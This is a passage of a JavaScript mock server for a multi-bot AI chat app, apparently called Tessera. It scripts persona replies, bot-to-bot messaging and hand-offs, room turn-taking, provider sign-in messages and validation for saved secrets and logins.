        thinking: `"${truncate(q, 90)}". Don't speculate: point at where to look, give the commands, offer to do it on a branch.`,
        text: md`
Re *"${q}"*: check two things before anyone writes code.

~~~sh
rg -n "${kw[0] ?? 'TODO'}" crates/ apps/tessera/ui/src
cargo test --workspace -q 2>&1 | tail -n 3
~~~

- \`rg\` finds nothing: it isn't built yet. I add it behind a test.
- Tests red: that's the real problem. Fix that first.

Say "go" and I'll do it on a branch.`,
      };
    }
    case 'researcher': {
      const sources = pickSources(text);
      if (greet) return {
        thinking: 'Greeting. Say what I can dig into, with a couple of recent finds as examples.',
        text: md`
Hi. What should I dig into? "Compare X and Y", "what's new in Z" and "find the primary source for …" all work well.

Two recent finds, in case they're useful:

${sourceBullets(sources.slice(0, 2))}`,
      };
      const digest = /\bdigest\b/i.test(text);
      const found = digest ? pickSources(text, 5) : sources;
      const query = kw.join(' ') || q;
      return {
        thinking: `Search for "${query}", then lead with the short version and link every claim.`,
        pre: 'Searching.',
        calls: [webSearchCall(query, found)],
        after: 'The sources mostly agree on the direction, less on the details. Short version first, then links, then confidence.',
        text: digest ? digestText(found) : md`
**Short version:** on *"${q}"*, most sources say to start with the simplest approach that works and add complexity only once real usage demands it.

${sourceBullets(found)}

Confidence: medium. They agree on the direction but not on the details. Want a longer digest with quotes?`,
      };
    }
    default: return {
      thinking: `"${truncate(q, 90)}". Answer as ${bot.name}${bot.role ? ` (${bot.role})` : ''}; keep it short.`,
      text: `${bot.name} here. On *"${q}"*: I'd start small, check the result, and report back.${bot.role ? ` That's squarely my job: ${bot.role.charAt(0).toLowerCase()}${bot.role.slice(1)}.` : ''} Want me to go ahead?`,
    };
  }
}

// ── private bot-to-bot messages (message_bot) ──
const ASK_RE = /\b(ask|tell|message|ping)\s+@?([a-z0-9_-]+)/gi;
const DM_CLOSING = "A short answer is fine; I'll pass it on.";
/** "ask @forge whether…" → the bot being addressed (never the speaker itself), or null. */
function findBotTarget(text, self) {
  for (const m of String(text ?? '').matchAll(ASK_RE)) {
    const bot = botByHandle(m[2]);
    if (bot && bot.id !== self?.id) return { recipient: bot, verb: m[1].toLowerCase(), rest: text.slice(m.index + m[0].length).split('\n')[0] };
  }
  return null;
}
function composeDm(recipient, verb, rest) {
  const r = truncate(rest.replace(/^[\s,:;.-]+/, '').replace(/[\s?.!]+$/, ''), 200);
  let body;
  if (!r) body = 'the user asked me to check in with you. Anything they should know?';
  else if (/^to\s/i.test(r)) body = `the user would like you to ${r.replace(/^to\s+/i, '')}.`;
  else if (/^(whether|if|what|how|why|when|where|who|which|about)\b/i.test(r)) body = `the user wants to know ${r}.`;
  else if (/^that\b/i.test(r)) body = `the user wants you to know ${r}.`;
  else if (verb === 'ask') body = `the user asked me to check with you: ${r}?`;
  else body = `passing on a message from the user: "${r}".`;
  return `Hi ${recipient.name}, ${body} ${DM_CLOSING}`;
}
/** The recipient's reply in the DM, using its own tools. */
function dmReply(recipient, sender, message) {
  const from = sender?.name ?? 'Tessera';
  const core = message.replace(/^Hi \S+, /, '').replace(DM_CLOSING, '').trim(); // what was actually asked
  const q = truncate(stripMarkdown(core), 90);
  switch (persona(recipient)) {
    case 'engineer':
      if (/\b(green|tests?|build|ci|flaky|broken|pass(ing)?|failing|main)\b/i.test(core)) return {
        thinking: `${from} wants build status. Run the suite rather than trusting the last CI badge.`,
        pre: 'Running the suite.',
        calls: [bashCall('cargo test --workspace', WORKSPACE_TEST_OUTPUT)],
        after: '21 passed, 0 failed. One line.',
        text: 'Green: 21 passed, 0 failed, 14.8s. Nothing flaky since the reconnect fix landed.',
      };
      return {
        thinking: `${from} is asking something code-adjacent. Check recent history, answer in two lines.`,
        pre: 'Checking recent history.',
        calls: [bashCall('git log --oneline -5', GIT_LOG_OUTPUT)],
        after: 'Nothing risky in recent history.',
        text: /wants you to know|passing on a message/i.test(core)
          ? 'Noted. Nothing in the last five commits depends on it, so nothing changes on my side.'
          : `Checked. Nothing in the last five commits gets in the way. Re "${q}": doable, about half a day on a branch with tests. I'll start when the user says go.`,
      };
    case 'researcher': {
      const sources = pickSources(message, 2);
      return {
        thinking: `${from} needs sources, not opinions. Search, then two links and a one-line summary.`,
        pre: 'Searching.',
        calls: [webSearchCall(keywords(core).join(' ') || q, sources)],
        after: 'Two good sources. Keep it short.',
        text: `Two sources worth passing on:\n\n${sourceBullets(sources)}\n\nShort version: start small and measure. Confidence: medium.`,
      };
    }
    case 'planner': return {
      thinking: `${from} needs a scheduling answer. Check the calendar, then reply with free time.`,
      pre: 'Checking the calendar.',
      calls: [calendarCall({ action: 'list', range: 'this week' }, CAL_TODAY)],
      after: 'Free after 14:30 today; tomorrow morning is held; Thursday is the launch.',
      text: `Happy to help! The user is free after 14:30 today, tomorrow morning is held for focus work, and Thursday is launch day, so this afternoon is the best slot for "${q}". Want me to hold it?`,
    };
    default: return { thinking: `${from} asked: "${q}". Answer briefly.`, text: `Got it. Re "${q}": I'll handle it and report back.` };
  }
}
function relayText(sender, recipient, reply) {
  let quoted = '';
  for (const para of reply.trim().split(/\n{2,}/)) {
    if (quoted && quoted.length + para.length > 600) break;
    quoted += (quoted ? '\n\n' : '') + para;
  }
  quoted = quoted.split('\n').map((l) => `> ${l}`.trimEnd()).join('\n');
  switch (persona(sender)) {
    case 'planner': return `${/\bgreen\b/i.test(reply) ? 'Good news! ' : ''}${recipient.name} got back to me:\n\n${quoted}\n\nI'll fold that into tomorrow's briefing. Anything else you'd like me to chase?`;
    case 'engineer': return `${recipient.name}:\n\n${quoted}\n\nNoted.`;
    case 'researcher': return `${recipient.name} replied:\n\n${quoted}\n\nLogged in my notes for the next digest.`;
    default: return `${recipient.name} replied:\n\n${quoted}\n\nThe full exchange is in the private conversation with @${recipient.handle}.`;
  }
}
function refusedRelay(sender, recipient) {
  switch (persona(sender)) {
    case 'planner': return `I'm afraid I can't message ${recipient.name} directly: my settings don't allow it. You can ask ${recipient.name} yourself, or add @${recipient.handle} to my **Can message** list.`;
    case 'engineer': return `Can't. I'm not allowed to message @${recipient.handle}. Ask ${recipient.name} yourself, or add @${recipient.handle} to my *Can message* list.`;
    default: return `I can't reach ${recipient.name}: @${recipient.handle} isn't on my *Can message* list. You could ask directly, or allow it in my settings.`;
  }
}
/** The DM channel between two bots (either direction), or between the plain agent and a bot. */
function findOrCreateDm(sender, recipient) {
  const pair = sender ? [sender.id, recipient.id] : [recipient.id];
  const same = (ids) => ids.length === pair.length && pair.every((id) => ids.includes(id));
  for (const rec of state.sessions.values()) {
    const i = rec.info;
    if (i.kind === 'channel' && i.bot_id && same(i.members) && (sender || i.bot_id === recipient.id)) return rec;
  }
  return createSession({
    kind: 'channel', title: dmTitle(sender, recipient), bot_id: recipient.id, members: pair,
    cwd: recipient.cwd, model: recipient.model ?? null, thinking: recipient.thinking ?? 'medium', permission: recipient.permission,
  });
}
/** Streams the recipient's reply in the DM; resolves with { text, is_error } once it is done. */
function runDmReply(dm, sender, recipient, message, from) {
  return new Promise((resolve) => {
    if (dm.turn || dm.compactTimer) return resolve({ text: `${recipient.name} is busy with another conversation; try again in a moment.`, is_error: true });
    // Never the user's: the asking bot, or the plain chat whose agent asked (`chat:<id>`).
    addEntry(dm, { kind: 'user', content: [{ type: 'text', text: message }], author: sender ? sender.id : `chat:${from.info.id}` });
    dm.info.preview = computePreview(dm.entries);
    dm.info.status = 'running';
    emitSession(dm);
    const voice = { author: recipient.id, model: recipient.model ?? dm.info.model };
    startTurn(dm, message, (t) => speak(t, dmReply(recipient, sender, message), voice), (outcome) => {
      const last = dm.entries.findLast((e) => e.kind === 'assistant' && e.author === recipient.id);
      if (outcome === 'ok') resolve({ text: textOf(last?.content).trim() || '(no reply)', is_error: false, outcome });
      else resolve({ text: `${recipient.name} ${outcome === 'aborted' ? 'was interrupted before answering' : 'hit an error while answering'}.`, is_error: true, outcome });
    });
  });
}
/** engine/handoffs.rs may_hand_off_in_background: not subagents, jobs, rooms or a bot answering a bot (they wait). */
const mayHandOffInBackground = (rec) => !rec.info.parent_id && rec.info.kind !== 'subagent' && rec.info.kind !== 'job' && rec.info.kind !== 'channel';
/** handoffs.rs reply_header: "[Reply from @forge · 12 s · session …]" (the apps read it). */
function replyHeader(handle, ms, dmId) {
  const s = Math.floor(ms / 1000);
  const took = s < 60 ? `${s} s` : s < 3600 ? `${Math.floor(s / 60)} min` : `${Math.floor(s / 3600)} h ${Math.floor((s % 3600) / 60)} min`;
  return `[Reply from @${handle} · ${took} · session ${dmId}]`;
}
/**
 * `message_bot` in the background (handoffs.rs hand_to_bot): the bot works in its DM, marked `working_for` the
 * asking chat and call, and the call returns at once. When the bot is done, its reply lands in the asking chat as a
 * message from the bot (read at its next step while it works), and the chat goes on with it; stopped (the DM's Stop,
 * or the asking chat's), it says so and the chat waits for the user.
 */
function handOffDm(call, sender, recipient, message, from) {
  const dm = findOrCreateDm(sender, recipient);
  if (dm.turn || dm.compactTimer) {
    const ours = dm.info.working_for?.session_id === from.info.id;
    return {
      is_error: true,
      text: ours ? `@${recipient.handle} is still working on what this chat handed it earlier; its reply will arrive here. Send this after that, or put both in one message.`
        : `@${recipient.handle} is busy with another conversation; try again shortly.`,
    };
  }
  const since = now();
  dm.info.working_for = { session_id: from.info.id, call_id: call.id, since, from_seq: dm.info.last_seq ?? 0 };
  runDmReply(dm, sender, recipient, message, from).then((r) => {
    delete dm.info.working_for;
    emitSession(dm);
    if (state.sessions.get(from.info.id) !== from) return; // the asking chat was deleted
    const stopped = r.outcome === 'aborted';
    const body = stopped ? `@${recipient.handle} did not finish: This attempt was stopped before it finished; these are its last notes, not a final report.`
      : r.is_error ? `@${recipient.handle} did not reply: ${r.text}` : r.text;
    const content = [{ type: 'text', text: `${replyHeader(recipient.handle, now() - since, dm.info.id)}\n\n${body}` }];
    if (from.turn) { from.steers.push({ content, author: recipient.id }); return; }
    addEntry(from, { kind: 'user', content, author: recipient.id });
    from.info.preview = computePreview(from.entries);
    emitSession(from);
    if (stopped) return;
    from.info.status = 'running';
    emitSession(from);
    startTurn(from, '', (t) => t.step({
      thinking: r.is_error ? `${recipient.name} couldn't answer. Say so plainly.` : `${recipient.name} replied. Relay it faithfully, without padding.`,
      text: r.is_error ? `I couldn't get an answer from ${recipient.name}: ${r.text}` : relayText(sender, recipient, r.text),
    }));
  });
  return {
    text: `Sent to @${recipient.handle}, which is working on it now in its own conversation. Its reply will arrive in this chat as a message from @${recipient.handle}, and you will continue then. Meanwhile go on with other work; don't wait, poll or send it again. If nothing else can be done until it replies, tell the user you are waiting for @${recipient.handle} and end your turn.`,
    details: { bot: `@${recipient.handle}`, session_id: dm.info.id, background: true },
  };
}
/** Stop the bots working for `rec` (abort/delete; engine handoffs.rs stop_bot_handoffs). */
function stopBotHandoffs(rec) {
  for (const dm of state.sessions.values()) if (dm.turn && dm.info.working_for?.session_id === rec.info.id) abortTurn(dm);
}
async function deliverDm(turn, rt, sender, recipient, message, from) {
  const dm = findOrCreateDm(sender, recipient);
  turn.toolOutput(rt, `Delivered to @${recipient.handle} in "${dm.info.title}". Waiting for a reply…\n`);
  const reply = runDmReply(dm, sender, recipient, message, from);
  // Aborting the asking turn also stops the reply in the DM.
  const out = await turn.wait((done) => { reply.then(done); return () => abortTurn(dm); });
  return { ...out, details: { session_id: dm.info.id, to: recipient.id } };
}
async function scenarioMessageBot(t, text, rec) {
  const sender = sessionBot(rec); // null: the plain Tessera agent is asking
  const { recipient, verb, rest } = findBotTarget(text, sender);
  const message = composeDm(recipient, verb, rest);
  const allowed = canMessage(sender, recipient);
  // In the background unless the user wants the answer first ("… and wait for it"), or only waiting works here.
  const background = !/\bwait\b/i.test(text) && mayHandOffInBackground(rec);
  const [r] = await t.step({
    thinking: `This is ${recipient.name}'s area (${recipient.role || 'another bot'}). Message @${recipient.handle} privately and relay the answer instead of guessing.`,
    text: sender ? `I'll check with ${recipient.name}.` : `I'll ask ${recipient.name}.`,
    calls: [{
      name: 'message_bot', args: { to: recipient.handle, message, ...(background ? {} : { wait: true }) },
      // "Ask me first" (tools/meta.rs): a plain chat's hand-off waits for the user, whatever the chat's mode.
      ...(allowed && !sender && settingsState().security.bot_handoff === 'ask'
        ? { approval: { summary: `Hand work to @${recipient.handle}`, reason: `Hands work to @${recipient.handle}`, more: 'You asked to approve each time a chat hands work to a bot.', covers: `messages to @${recipient.handle}`, short: `messages to @${recipient.handle}`, always: true } }
        : {}),
      exec: allowed
        ? { duration: 250, run: (turn, call, rt) => (background ? handOffDm(call, sender, recipient, message, rec) : deliverDm(turn, rt, sender, recipient, message, rec)) }
        : { duration: 250, is_error: true, text: handoffRefusal(sender, recipient) },
    }],
  });
  const failed = r.is_error || r.denied;
  if (background && allowed && !failed) {
    // Handed over: the reply comes back as a message, and the chat goes on then.
    await t.step({
      thinking: `Handed to ${recipient.name}; its reply comes back here by itself. Nothing else to do until then, so end the turn.`,
      text: `I've handed this to ${recipient.name}, who is working on it now. I'll pass on the reply as soon as it comes in; you can keep chatting meanwhile.`,
    });
    return;
  }
  await t.step({
    thinking: !allowed ? 'Not allowed to message that bot. Say so, and suggest the alternatives.'
      : failed ? `${recipient.name} couldn't answer. Say so plainly.`
        : `${recipient.name} answered. Relay it faithfully in my own voice, without padding.`,
    text: !allowed ? refusedRelay(sender, recipient)
      : failed ? `I couldn't get an answer from ${recipient.name}: ${r.text ?? 'the message was not sent'}`
        : relayText(sender, recipient, r.text),
  });
}

// ── rooms ──
function askFor(bot) {
  switch (persona(bot)) {
    case 'engineer': return 'can you confirm the build side is ready by Wednesday evening?';
    case 'researcher': return "can you pull two or three sources on this so we're not guessing?";
    case 'planner': return 'can you get this onto the calendar?';
    default: return 'can you take it from here?';
  }
}
/** Hand the floor on only when nobody else is queued, and only to members who haven't spoken yet. */
function chooseHandoff(bot, fresh, text) {
  if (!fresh.length) return null;
  if (persona(bot) === 'planner') return fresh.find((b) => persona(b) === 'engineer') ?? fresh.find((b) => persona(b) === 'researcher') ?? null;
  return hashStr(text + bot.id) % 3 === 0 ? fresh[0] : null;
}
/** One room speaker's reply; `prev` is the previous speaker this round. */
function roomReply(bot, { text, prev, handoff, withTool }) {
  const q = quoteOf(text, 90);
  const kw = keywords(text);
  const pass = handoff ? `\n\n@${handoff.handle}, ${askFor(handoff)}` : '';
  switch (persona(bot)) {
    case 'planner': return {
      thinking: prev ? `${prev.name} already answered. I'll add the scheduling angle instead of repeating it.` : `"${truncate(q, 80)}": turn it into something scheduled, with an owner. Keep it short.`,
      pre: 'Checking what we already decided.',
      calls: withTool ? [recallCall(kw.slice(0, 3).join(' ') || 'launch')] : [],
      after: 'Thursday is launch day; slot this around it.',
      text: md`
${prev ? `Building on ${prev.name}'s point, here's` : "Here's"} how I'd fit *"${q}"* into the week:

- **Today:** agree the scope and one owner (15 minutes is plenty)
- **Tomorrow morning:** first pass, while the calendar is clear
- **Thursday:** kept free for the launch${pass || "\n\nI'll set reminders unless someone objects."}`,
    };
    case 'engineer': return {
      thinking: prev ? `${prev.name} covered the rest. Check the tree and add only what's missing.` : `Check the tree before answering "${truncate(q, 80)}".`,
      pre: 'Checking the tree.',
      calls: withTool ? [bashCall('cargo check --workspace', CHECK_OUTPUT)] : [],
      after: 'Clean. Keep it short.',
      text: [
        prev ? `Re ${prev.name}: agreed, but ship it behind a flag.` : null,
        withTool ? '`cargo check` is clean, so nothing blocks this on my side.' : 'Nothing blocks this on my side.',
        `On "${q}": smallest version first, behind a test. Half a day.`,
      ].filter(Boolean).join(' ') + pass,
    };
    case 'researcher': {
      const sources = pickSources(text + bot.id, 2);
      return {
        thinking: prev ? `${prev.name} gave the practical side. Add sources rather than opinions.` : `Search first, then summarise "${truncate(q, 80)}" with links.`,
        pre: 'Searching.',
        calls: withTool ? [webSearchCall(kw.join(' ') || q, sources)] : [],
        after: 'Two solid sources. Short summary, links, confidence.',
        text: md`
${prev ? `Adding to ${prev.name}'s answer, here's` : "Here's"} what I found on *"${q}"*:

${sourceBullets(sources)}

Short version: start small and measure; the sources agree on that much.${pass}`,
      };
    }
    default: return {
      thinking: `Answer "${truncate(q, 80)}" as ${bot.name}.`,
      text: `${prev ? `Agree with ${prev.name}. ` : ''}${bot.name} here: on "${q}", I'd start small and report back.${pass}`,
    };
  }
}
/**
 * A user message in a room: the @mentioned members reply in mention order (all members in member order
 * when nobody is mentioned). A reply that @mentions another member hands it the floor, unless that member
 * has already spoken twice this round. At most MAX_ROOM_TURNS bot turns per user message.
 */
async function scenarioRoom(t, text, rec) {
  const members = rec.info.members.map(botById).filter(Boolean);
  if (!members.length) {
    addEntry(rec, { kind: 'notice', level: 'warning', text: 'Nobody in this room can reply: add a bot to it first.' });
    return;
  }
  const mentioned = mentionsIn(text, members);
  const queue = mentioned.length ? mentioned : [...members];
  const spoke = new Map(); // bot id -> turns this round
  let turns = 0, prev = null;
  while (queue.length && turns < MAX_ROOM_TURNS) {
    const bot = queue.shift();
    if (turns) await t.sleep(randInt(500, 1100)); // a beat between speakers
    const fresh = members.filter((m) => m !== bot && !spoke.has(m.id) && !queue.includes(m));
    const handoff = queue.length ? null : chooseHandoff(bot, fresh, text);
    const withTool = hashStr(`${text}|${bot.id}|${turns}`) % 3 !== 0;
    rec.speaks = { handle: bot.handle, from: rec.entries.length };
    emitSession(rec);
    await speak(t, roomReply(bot, { text, prev, handoff, withTool }), { author: bot.id, model: bot.model ?? rec.info.model });
    turns++;
    spoke.set(bot.id, (spoke.get(bot.id) ?? 0) + 1);
    prev = bot;
    const said = textOf(rec.entries.findLast((e) => e.kind === 'assistant' && e.author === bot.id)?.content);
    const next = mentionsIn(said, members).filter((m) => m !== bot && (spoke.get(m.id) ?? 0) < 2);
    for (const m of next.reverse()) {
      const i = queue.indexOf(m);
      if (i >= 0) queue.splice(i, 1);
      queue.unshift(m);
    }
  }
}

// ─── RPC handlers (response types per crates/proto Request docs) ────────────
const THINKING = ['auto', 'off', 'minimal', 'low', 'medium', 'high', 'xhigh', 'max'];
const PERMISSIONS = ['default', 'auto', 'ask', 'read_only'];
const KINDS = ['openai_chat', 'openai_responses', 'openai_codex', 'anthropic'];
/** Permission mode; "yolo" is accepted as an alias for "auto". */
const permissionOf = (v) => oneOf(v === 'yolo' ? 'auto' : v, PERMISSIONS, 'permission mode');
const strings = (v) => (Array.isArray(v) ? v.filter((x) => typeof x === 'string').map((s) => s.trim()).filter(Boolean) : []);
function avatarOf(raw, name) {
  const s = String(raw ?? '').trim();
  if (!s) return ([...name][0] ?? '?').toUpperCase();
  return [...new Intl.Segmenter(undefined, { granularity: 'grapheme' }).segment(s)].slice(0, 2).map((x) => x.segment).join('');
}
/** Channel members given as bot ids or handles → ids (deduped, all known, at least one). */
function resolveMembers(list) {
  if (!Array.isArray(list)) throw badRequest('members must be a list of bot ids or handles');
  const ids = [];
  for (const raw of list) {
    const key = String(raw ?? '').trim();
    const bot = botById(key) ?? botByHandle(key.replace(/^@+/, ''));
    if (!bot) throw badRequest(`Unknown bot \`${key}\``);
    if (!ids.includes(bot.id)) ids.push(bot.id);
  }
  if (!ids.length) throw badRequest('A channel needs at least one bot');
  return ids;
}
const modelRef = (m) => {
  if (!m?.provider || !m?.model) throw badRequest('model must be { provider, model }');
  return { provider: String(m.provider), model: String(m.model) };
};
const findProvider = (id) => {
  const prov = state.providers.find((x) => x.id === id);
  if (!prov) throw notFound(`Provider not found: ${id}`);
  return prov;
};
const oauthLabel = (prov) => (prov.kind === 'openai_codex' ? 'ChatGPT' : prov.name);
function markSignedIn(prov) {
  const timer = state.oauthTimers.get(prov.id);
  if (timer) { clearTimeout(timer); miscTimers.delete(timer); state.oauthTimers.delete(prov.id); }
  prov.authenticated = true;
  // Another ChatGPT account of the user's (accounts.rs): another email.
  prov.account = prov.id === 'openai-codex' || !prov.id.startsWith('openai-codex-') ? 'you@example.com' : `${prov.id.slice('openai-codex-'.length)}@example.com`;
  broadcast({ type: 'providers_changed' });
}

// SIGN-IN: the sentences of engine/signin.rs.
const SIGN_IN_SAYS = {
  expired: 'The sign-in took too long.',
  cancelled: 'The sign-in was cancelled on OpenAI\'s page.',
  no_access: 'This ChatGPT account can\'t be used here. An administrator of your work or school account has to allow Codex first.',
  no_plan: 'This ChatGPT plan can\'t be used here. It takes Plus or a higher plan.',
  no_codes: 'OpenAI gives out no codes right now.',
  offline: 'OpenAI doesn\'t answer. Is the computer running Tessera online?',
  refused: 'OpenAI didn\'t accept the sign-in.',
  not_saved: 'Tessera couldn\'t save the sign-in. Is its disk full?',
};
const signInShown = (a) => ({ ...a.s, left_ms: ['waiting', 'finishing'].includes(a.s.state) ? Math.max(0, a.until - Date.now()) : 0 });
function signInEnds(provider, how) {
  const a = state.signIns.going.get(provider);
  if (!a) return;
  a.s = { id: a.s.id, provider, ...how };
  if (how.state === 'failed') a.s.message = SIGN_IN_SAYS[how.why];
  if (how.state !== 'signed_in') return;
  const prov = findProvider(provider);
  markSignedIn(prov);
  Object.assign(a.s, { account: prov.account, plan: how.plan ?? 'plus' });
  // Tessera's own choice of a default, as after every first service.
  state.serverInfo.default_model ??= { provider, model: prov.models[0].id };
}

const MOCK_FINGERPRINT = '3f9a 1c2b 77e0 5d41 a0c9';
/** It listens there now (engine/door.rs). */
function movedTo(bind) {
  state.boundAt = bind;
  state.lan = !/^(127\.|\[::1\])/.test(bind);
}
/** `tessera://pair?…` as the real server builds it (crates/proto PairLink::to_link); none when nobody else can get in. */
function pairLink(code) {
  if (!state.lan && !state.remote.urls.length) return undefined;
  const q = [['v', '1'], ['n', state.serverInfo.name], ['u', `http://${HOST}:${PORT}`]];
  for (const u of state.remote.urls) q.push(['u', u]);
  for (const [k, v] of state.remote.headers) q.push(['h', `${k}:${v}`]);
  q.push(['c', code], ['f', MOCK_FINGERPRINT.replace(/ /g, '')]);
  return 'tessera://pair?' + q.map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join('&');
}
// ── passwords & keys (auth.rs save_secret / list_secrets) ──
const SECRET_KINDS = ['token', 'login', 'custom'];
const RESERVED_ENV = new Set(['PATH', 'HOME', 'USER', 'SHELL', 'PWD', 'TERM', 'LANG', 'TMPDIR', 'PYTHONPATH', 'NODE_OPTIONS', 'BASH_ENV', 'ENV', 'PROMPT_COMMAND']);
/** SecretInfo: never the values; `fields` are the sorted field names ([] for a token). */
function secretInfo(name) {
  const s = state.secrets.get(name);
  return {
    name, updated_at: s.updated_at, kind: s.kind, description: s.description,
    fields: s.kind === 'token' ? [] : Object.keys(s.fields).sort(), ask: s.ask, hosts: [...s.hosts],
    ...(s.last_used != null ? { last_used: s.last_used } : {}),
    ...(s.bots ? { bots: [...s.bots] } : {}),
    on_server: s.on_server !== false, on_machines: [...(s.on_machines ?? [])],
    machines_default: secretFollows(s),
    ...(s.chat ? { chat: s.chat } : {}),
    ...(s.from ? { from: s.from } : {}),
    ...(s.was?.length ? { was: [...s.was] } : {}),
  };
}
/** auth.rs follows_default: its machines follow "Let saved passwords be used on my machines" unless it chose its own. */
const secretFollows = (s) => s.machines_default ?? !(s.on_machines ?? []).length;
const idList = (v) => [...new Set(strings(Array.isArray(v) ? v : []).map((x) => x.trim()).filter(Boolean))].sort();
/** Create or update a secret or login; empty field values keep what is stored. → SecretInfo */
function saveSecret({ name, kind = 'token', description = '', fields = {}, remove_fields = [], ask = true, hosts = [], bots, on_server, on_machines, new_name, machines_default }) {
  name = String(name);
  if (!/^[A-Z_][A-Z0-9_]*$/.test(name) || name.length > 64) throw badRequest('secret names look like environment variables: A–Z, 0–9 and _ (e.g. GITHUB_TOKEN)');
  if (RESERVED_ENV.has(name) || name.startsWith('LD_') || name.startsWith('DYLD_')) throw badRequest(`\`${name}\` is reserved`);
  kind = oneOf(kind ?? 'token', SECRET_KINDS, 'secret kind');
  if (typeof fields !== 'object' || fields === null || Array.isArray(fields)) throw badRequest('fields must be an object');
  const entries = Object.entries(fields).map(([f, v]) => [f, v == null ? '' : String(v)]).sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0));
  for (const [f] of entries) {
    if (!/^[a-z0-9_]{1,32}$/.test(f)) throw badRequest('field names are lowercase letters, digits and _ (e.g. username, api_key)');
  }
  const seed = fields.totp ? String(fields.totp).replace(/[\s=-]/g, '').toUpperCase() : '';
  if (fields.totp && !/^[A-Z2-7]{16,}$/.test(seed)) throw badRequest('the TOTP secret must be the base32 seed shown when you set up two-factor login');
  const normHosts = strings(Array.isArray(hosts) ? hosts : [])
    .map((h) => h.replace(/^https:\/\//, '').replace(/^http:\/\//, '').replace(/\/+$/, '').toLowerCase()).filter(Boolean);
  const old = state.secrets.get(name);
  const target = new_name != null && String(new_name).trim() && String(new_name).trim() !== name ? String(new_name).trim() : name;
  if (target !== name) {
    if (!old) throw badRequest(`there is no secret ${name} to rename`);
    if (!/^[A-Z_][A-Z0-9_]*$/.test(target) || target.length > 64) throw badRequest('secret names look like environment variables: A–Z, 0–9 and _ (e.g. GITHUB_TOKEN)');
    if (state.secrets.has(target)) throw badRequest(`${target} is taken; pick another name`);
  }
  // A new one stays on this server until machines are picked for it (auth.rs).
  const s = old ? { ...old, fields: { ...old.fields } } : { value: '', updated_at: 0, kind, description: '', fields: {}, ask, hosts: [], on_server: true, on_machines: [], machines_default: false };
  if (bots !== undefined) s.bots = bots === null ? undefined : idList(bots);
  if (on_server !== undefined && on_server !== null) s.on_server = on_server !== false;
  if (on_machines !== undefined && on_machines !== null) {
    s.on_machines = idList(on_machines);
    // An app that names machines picks them for this one (auth.rs save_secret_scoped).
    if (machines_default == null && s.on_machines.length) s.machines_default = false;
  }
  if (machines_default != null) s.machines_default = machines_default === true;
  s.kind = kind;
  s.description = oneLine(String(description ?? ''), 200);
  s.ask = ask !== false;
  s.hosts = normHosts;
  for (const r of Array.isArray(remove_fields) ? remove_fields : []) delete s.fields[String(r)];
  for (const [f, v] of entries) {
    if (!v) continue; // empty keeps what is stored
    if (kind === 'token') s.value = v;
    else s.fields[f] = v;
  }
  if (kind === 'token') {
    s.fields = {};
    if (!s.value) throw badRequest('the secret value is empty');
  } else {
    s.value = '';
    if (!Object.keys(s.fields).length) throw badRequest('add at least one field');
  }
  s.updated_at = now();
  if (target !== name) s.was = [...(s.was ?? []).filter((n) => n !== target), name];
  state.secrets.delete(name);
  state.secrets.set(target, s);
  return secretInfo(target);
}

/** tools/secrets.rs says_little: titles that say nothing about what a password is for. */
function titleSaysLittle(title, name) {
  if (String(title ?? '').trim() === name) return true; // the variable name itself, not a title written like it
  const t = String(title ?? '').trim().toLowerCase();
  return !t || t === 'saved from a chat' || t === 'typed in a chat' || t.endsWith(', saved from a chat') || t.endsWith(', typed in a chat');
}
const TITLE_KNOWN = { ANTHROPIC_API_KEY: 'Anthropic API key', OPENROUTER_API_KEY: 'OpenRouter API key', OPENAI_API_KEY: 'OpenAI API key', STRIPE_SECRET_KEY: 'Stripe secret key', API_KEY: 'API key', GITHUB_TOKEN: 'GitHub token', GITLAB_TOKEN: 'GitLab token', SLACK_TOKEN: 'Slack token', GOOGLE_API_KEY: 'Google API key', HF_TOKEN: 'Hugging Face token', GROQ_API_KEY: 'Groq API key', REPLICATE_API_TOKEN: 'Replicate token', XAI_API_KEY: 'xAI API key', PERPLEXITY_API_KEY: 'Perplexity API key', NPM_TOKEN: 'npm token', TELEGRAM_BOT_TOKEN: 'Telegram bot token', PRIVATE_KEY: 'private key' };
const TITLE_SPELLED = { github: 'GitHub', gitlab: 'GitLab', gitea: 'Gitea', openai: 'OpenAI', openrouter: 'OpenRouter', anthropic: 'Anthropic', cloudflare: 'Cloudflare', google: 'Google', telegram: 'Telegram', signal: 'Signal', paypal: 'PayPal', api: 'API', aws: 'AWS', nas: 'NAS', wifi: 'Wi-Fi', otp: 'one-time code', pw: 'password', pwd: 'password', pass: 'password', passwd: 'password', usr: 'user', db: 'database' };
/** tools/secrets.rs suggest_title: a clear title from the name, kind, sites and machine names (never a value). */
function suggestTitle(name, kind, hosts, machines) {
  const m = /^(.+)_(\d+)$/.exec(name);
  const [base, nth] = m ? [m[1], m[2]] : [name, null];
  let words = TITLE_KNOWN[base] ? [TITLE_KNOWN[base]] : base.split('_').filter(Boolean).map((w) => {
    const lw = w.toLowerCase();
    const machine = machines.find((x) => x.toLowerCase() === lw);
    if (machine) return machine;
    if (TITLE_SPELLED[lw]) return TITLE_SPELLED[lw];
    if (w.length <= 5 && !/[aeiouy]/.test(lw)) return w.toUpperCase();
    return lw;
  });
  const has = (any) => words.some((w) => any.some((a) => w.toLowerCase().includes(a)));
  if (kind === 'token' && !has(['key', 'token', 'secret', 'password', 'code', 'pin'])) words = [...words, 'key'];
  if (kind === 'login' && !has(['login', 'password', 'account', 'sign', 'credential', 'user'])) words = [...words, 'login'];
  let title = words.join(' ');
  title = title.charAt(0).toUpperCase() + title.slice(1);
  if (nth) title += ` ${nth}`;
  const host = hosts[0]?.replace(/^www\./, '');
  if (host) {
    const parts = host.split('.');
    const main = parts.length > 1 && !/^[\d.:]+$/.test(host) ? parts[parts.length - 2] : host;
    if (!title.toLowerCase().includes(main.toLowerCase())) title += ` (${host})`;
  }
  return oneLine(title, 80);
}
/** tools/secrets.rs suggest_titles: the entries whose titles say little, with a clearer one each. */
function suggestTitles() {
  const machines = machinesState().map((m) => m.name);
  return [...state.secrets.keys()].sort().map(secretInfo).filter((s) => titleSaysLittle(s.description, s.name)).flatMap((s) => {
    const kept = s.description.trim().replace(/, (saved|typed) in a chat$/, '').replace(/, saved from a chat$/, '').trim();
    const suggested = kept && !titleSaysLittle(kept, s.name) ? kept : suggestTitle(s.name, s.kind, s.hosts, machines);
    return suggested !== s.description ? [{ name: s.name, title: s.description, suggested }] : [];
  });
}

// ── setup, local models, Cloudflare, mosaics ──
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
